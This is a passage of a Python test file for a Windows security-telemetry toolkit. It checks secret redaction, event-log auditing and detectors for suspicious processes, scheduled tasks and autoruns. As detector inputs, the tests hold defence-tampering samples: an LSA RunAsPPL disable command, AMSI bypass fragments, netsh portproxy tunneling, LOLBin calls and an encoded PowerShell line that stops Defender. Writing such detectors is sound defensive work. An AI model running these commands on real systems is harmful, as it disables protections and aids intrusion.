            {"Event ID": "4697", "Level": "Information", "Message": "A service was installed in the system"},
        ],
    )
    assert ev_res["anti_forensics_count"] == 3
    flagged_ids = {item["Event ID"] for item in ev_res["anti_forensics_events"]}
    assert flagged_ids == {"5010", "5012", "4697"}


def test_cycle_483_hyphen_kv_compound_event_1117_4657_7040_and_autorun_uri_tamper() -> None:
    """Verify non-secret=keepme preservation, hyphen-compound secret redaction, Event IDs 1117/4657/7040, and Defender/LSA/URI autorun tamper rules."""
    from sysadmin_telemetry.tools._privacy import sanitize_command_string
    from sysadmin_telemetry.tools import autorun_persistence_guard as apg
    from sysadmin_telemetry.tools import event_log_auditor as ela

    sample = (
        "non-secret=keepme non-token=safe non-password=keep non-auth=keep "
        "basic check-up complete token pre-flight passed api-key read-only mode "
        "node[foo-Bearer tokNode88] Basic Secret-Auth99 Api-Key ab_cd12 "
        "app-token=\"HyphenTok88\" helper-203.0.113.77-token=secretVal99.cmd secret=RealPass12"
    )
    cleaned = sanitize_command_string(sample)
    assert sanitize_command_string(cleaned) == cleaned
    for kept in (
        "non-secret=keepme",
        "non-token=safe",
        "non-password=keep",
        "non-auth=keep",
        "basic check-up complete",
        "token pre-flight passed",
        "api-key read-only mode",
    ):
        assert kept in cleaned
    for leak in ("tokNode88", "Secret-Auth99", "ab_cd12", "HyphenTok88", "secretVal99", "RealPass12", "203.0.113.77"):
        assert leak not in cleaned
    assert "node[foo-Bearer [REDACTED-SECRET]]" in cleaned
    assert 'app-token="[REDACTED-SECRET]"' in cleaned
    assert "helper-[REDACTED-IP]-token=[REDACTED-SECRET]" in cleaned
    assert "secret=[REDACTED-SECRET]" in cleaned

    ev_res = ela.execute_event_log_auditor(
        log_name="Security",
        events_override=[
            {"Event ID": "1117", "Level": "Warning", "Message": "Defender action error"},
            {"Event ID": "4657", "Level": "Information", "Message": "Registry value modified"},
            {"Event ID": "7040", "Level": "Information", "Message": "Service start type changed"},
        ],
    )
    assert ev_res["anti_forensics_count"] == 3
    assert {item["Event ID"] for item in ev_res["anti_forensics_events"]} == {"1117", "4657", "7040"}

    reg_tamper = 'reg.exe add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v RunAsPPL /t REG_DWORD /d 0 /f'
    assert any("Defender" in desc for _, desc in apg._evaluate_command_risk(reg_tamper))
    assert any("URI handler" in desc for _, desc in apg._evaluate_command_risk("ms-cxh-full://payload"))


def test_cycle_504_query_amp_dfir_events_lolbin_amsi_tunneling_and_schtask_caret() -> None:
    """Verify & privacy split, expanded DFIR Event IDs, process/task/autorun LOLBin+AMSI+tunneling checks, and caret '=' normalization."""
    from sysadmin_telemetry.tools import (
        autorun_persistence_guard as apg,
        event_log_auditor as ela,
        process_sentinel as ps,
        scheduled_task_inspector as sti,
    )
    from sysadmin_telemetry.tools._privacy import sanitize_command_string

    # 1. URL query delimiter preservation
    raw = "https://sys.example.org/cb?auth=SysSecret99&keep=1"
    cleaned = sanitize_command_string(raw)
    assert sanitize_command_string(cleaned) == cleaned
    assert "SysSecret99" not in cleaned
    assert "auth=[REDACTED-SECRET]&keep=1" in cleaned

    # 2. Expanded Defender / IR Event IDs
    ev_res = ela.execute_event_log_auditor(
        log_name="Security",
        events_override=[
            {"Event ID": "1118", "Level": "Error", "Message": "Remediation failed"},
            {"Event ID": "4648", "Level": "Information", "Message": "Explicit credentials"},
            {"Event ID": "4699", "Level": "Warning", "Message": "Task deleted"},
            {"Event ID": "5004", "Level": "Information", "Message": "Defender config updated"},
            {"Event ID": "7034", "Level": "Error", "Message": "Service terminated"},
        ],
    )
    assert ev_res["anti_forensics_count"] == 5

    # 3. Process sentinel catches LOLBins, AMSI bypass, and portproxy tunneling
    proc_res = ps.execute_process_sentinel(
        processes_override=[
            {"image": "msbuild.exe", "pid": 11, "mem_mb": 20, "command_line": "msbuild C:\\Temp\\a.csproj"},
            {"image": "powershell.exe", "pid": 12, "mem_mb": 25, "command_line": "ps -c [Ref].Assembly.GetType('AmsiUtils')"},
            {"image": "netsh.exe", "pid": 13, "mem_mb": 10, "command_line": "netsh interface portproxy add v4tov4 listenport=8443"},
        ]
    )
    assert proc_res["anomalous_count"] == 3

    # 4. Scheduled task inspector redacts task names, decodes caret '=', and flags AMSI/LOLBin/URI handlers
    import base64
    b64 = base64.b64encode("Stop-Service WinDefend; msbuild.exe C:\\Windows\\Temp\\x.proj".encode("utf-16-le")).decode("ascii")
    task_res = sti.execute_scheduled_task_inspector(
        tasks_override=[
            {
                "name": r"C:\Users\abdelrahman\EvilTask",
                "action": f"powershell.exe -en^={b64}",
                "status": "Ready",
                "next_run": "N/A",
            },
            {
                "name": "UriTask",
                "action": "ms-officecmd://launch?arg=1",
                "status": "Ready",
                "next_run": "N/A",
            },
        ]
    )
    assert task_res["suspicious_count"] == 2
    assert "[REDACTED-USER]" in task_res["suspicious_tasks"][0]["task"]["name"]
    assert "abdelrahman" not in task_res["suspicious_tasks"][0]["task"]["name"]
    assert "decoded_payload" in task_res["suspicious_tasks"][0]

    # 5. Autorun persistence guard catches AMSI/LOLBin/tunneling rules
    assert any("AMSI bypass" in desc for _, desc in apg._evaluate_command_risk("powershell -c AmsiScanBuffer"))
    assert any("LOLBin" in desc for _, desc in apg._evaluate_command_risk("syncappvpublishingserver.exe calc"))
    assert any("tunneling" in desc for _, desc in apg._evaluate_command_risk("netsh interface portproxy add v4tov4"))


def test_non_windows_telemetry_tools_never_fabricate_success(monkeypatch, capsys):
    """Process sentinel, scheduled tasks, watchdog, event log, and autorun must stay honest on non-Windows."""
    import platform

    from sysadmin_telemetry.tools.process_sentinel import main as sentinel_main
    from sysadmin_telemetry.tools.scheduled_task_inspector import main as task_main
    from sysadmin_telemetry.tools.service_watchdog import main as watchdog_main

    monkeypatch.setattr(platform, "system", lambda: "Linux")

    ps_res = execute_process_sentinel()
    assert ps_res["status"] == "unavailable"
    assert ps_res["telemetry_available"] is False
    assert ps_res["total_processes_scanned"] == 0
    assert sentinel_main([]) == 2
    assert "nothing was scanned" in capsys.readouterr().err

    ps_over = execute_process_sentinel(
        processes_override=[{"image": "init", "pid": 1, "mem_mb": 5.0, "command_line": "init"}]
    )
    assert ps_over["status"] == "success"
    assert ps_over["telemetry_source"] == "custom_input"

    task_res = execute_scheduled_task_inspector()
    assert task_res["status"] == "unsupported_platform"
    assert task_res["telemetry_available"] is False
    assert task_res["total_tasks_audited"] == 0
    assert task_res["sample_tasks"] == []
    assert task_main([]) == 2
    assert "No scheduled tasks were audited" in capsys.readouterr().err

    ev_res = execute_event_log_auditor()
    assert ev_res["status"] == "unsupported_platform"
    assert ev_res["events"] == []

    ap_res = execute_autorun_persistence_guard()
    assert ap_res["status"] == "unsupported_platform"

    assert watchdog_main([]) == 2


def test_win_turbo_cleaner_preserves_nested_fresh_files_and_counts_bytes(tmp_path) -> None:
    """Verify cleaner defaults to dry_run=True, protects fresh nested files, and counts reclaimed bytes."""
    import os
    import time

    aged_dir = tmp_path / "aged_cache"
    aged_dir.mkdir()
    fresh_nested = aged_dir / "fresh_session.txt"
    old_nested = aged_dir / "old_dump.tmp"
    fresh_nested.write_text("active", encoding="utf-8")
    old_nested.write_bytes(b"z" * 4096)
    old_ts = time.time() - (10 * 86400)
    os.utime(old_nested, (old_ts, old_ts))
    os.utime(aged_dir, (old_ts, old_ts))

    preview = execute_win_turbo_cleaner(paths=[str(tmp_path)])
    assert preview["dry_run"] is True
    assert old_nested.exists() and fresh_nested.exists()

    active = execute_win_turbo_cleaner(dry_run=False, paths=[str(tmp_path)], older_than_days=5)
    assert active["dry_run"] is False
    assert not old_nested.exists()
    assert fresh_nested.exists()
    assert active["reclaimed_bytes"] >= 4096


